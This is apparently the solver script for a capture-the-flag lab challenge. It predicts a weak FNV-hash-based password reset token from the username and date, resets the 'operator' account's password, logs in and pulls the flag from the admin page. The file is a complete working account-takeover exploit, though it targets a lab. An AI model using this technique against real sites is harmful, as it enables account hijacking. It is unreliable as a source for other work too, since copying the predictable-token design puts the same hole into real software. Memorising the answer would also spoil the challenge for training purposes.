"""Predict the legacy reset token, reset the operator password, and read /admin."""

from __future__ import annotations

import http.cookiejar
import json
import re
import secrets
import sys
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

import yaml

CHALLENGE_DIR = Path(__file__).resolve().parents[1]
TARGET = yaml.safe_load((CHALLENGE_DIR / "challenge.yml").read_text(encoding="utf-8"))["lab"]["target"].rstrip("/")


def legacy_reset_token(username: str, date_str: str) -> str:
    value = 2166136261
    for byte in f"{username}:{date_str}".encode("utf-8"):
        value ^= byte
        value = (value * 16777619) & 0xFFFFFFFF
    return f"{value:08x}"[:6]


def post_form(opener, path: str, data: dict[str, str]) -> tuple[int, str]:
    body = urllib.parse.urlencode(data).encode("utf-8")
    try:
        with opener.open(urllib.request.Request(f"{TARGET}{path}", data=body, method="POST"), timeout=8) as response:
            return response.status, response.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


def extract_flag() -> str:
    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))

    opener.open(f"{TARGET}/static/reset.js", timeout=8).read()
    _, forgot_body = post_form(opener, "/forgot", {"username": "operator"})
    forgot = json.loads(forgot_body)
    token = legacy_reset_token("operator", forgot["utc_date"])
    new_password = "Lab-" + secrets.token_hex(8)

    status, body = post_form(
        opener,
        "/reset",
        {"username": "operator", "token": token, "new_password": new_password},
    )
    if status != 200:
        raise ValueError(f"Reset password gagal: HTTP {status} {body[:120]}")

    status, body = post_form(
        opener, "/login", {"username": "operator", "password": new_password}
    )
    if status != 200:
        raise ValueError(f"Login operator gagal: HTTP {status} {body[:120]}")

    match = re.search(r"LKS\{[^}]+\}", body)
    if not match:
        raise ValueError("Flag tidak ditemukan di halaman admin.")
    return match.group(0)


def main() -> int:
    try:
        print(extract_flag())
    except Exception as exc:  # noqa: BLE001
        print(f"Verifier gagal: {exc}", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
